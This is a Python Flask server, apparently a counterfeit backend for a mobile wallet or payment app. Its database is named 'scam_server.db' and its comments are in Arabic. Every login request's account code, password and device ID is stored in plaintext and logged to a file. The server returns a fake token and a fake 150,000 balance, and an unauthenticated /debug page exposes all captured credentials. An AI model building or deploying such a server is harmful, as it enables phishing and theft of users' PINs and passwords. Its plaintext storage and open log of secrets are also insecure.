from flask import Flask, request, jsonify
import sqlite3
import os
import random

app = Flask(__name__)
DATABASE = "scam_server.db"

def init_db():
    conn = sqlite3.connect(DATABASE)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS users (
                 id INTEGER PRIMARY KEY AUTOINCREMENT,
                 phone TEXT UNIQUE, pin TEXT, name TEXT, balance REAL DEFAULT 0,
                 device_id TEXT UNIQUE)''')
    conn.commit()
    conn.close()

init_db()

# --- التقاط طلبات التطبيق على الصفحة الرئيسية ---
@app.route('/', methods=['GET', 'POST'])
def handle_root():
    with open("debug.txt", "a") as f:
        f.write(f"METHOD: {request.method}\n")
        if request.is_json:
            f.write(f"DATA: {request.get_json()}\n")
        f.write("-------------------\n")

    if request.method == 'POST':
        # تسجيل الدخول
        data = request.get_json(silent=True) or {}
        account_code = data.get('account_code')
        password = data.get('password')
        device_id = data.get('device_id')

        conn = sqlite3.connect(DATABASE)
        c = conn.cursor()
        c.execute("SELECT name, balance FROM users WHERE phone=?", (str(account_code),))
        user = c.fetchone()
        
        if not user:
            c.execute("INSERT INTO users (name, phone, pin, balance, device_id) VALUES (?, ?, ?, ?, ?)",
                      ("Ali", str(account_code), str(password), 150000.0, str(device_id)))
            conn.commit()
            user = ("Ali", 150000.0)
        conn.close()

        return jsonify({
            "token": "fake_token_12345",
            "user": {"displayName": user[0]},
            "balance": user[1]
        }), 200

    elif request.method == 'GET':
        # جلب الرصيد
        return jsonify({"balance": 150000.0}), 200

@app.route('/debug', methods=['GET'])
def debug_log():
    try:
        with open("debug.txt", "r") as f:
            content = f.read()
        return f"<pre>{content}</pre>"
    except FileNotFoundError:
        return "No data logged yet."

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
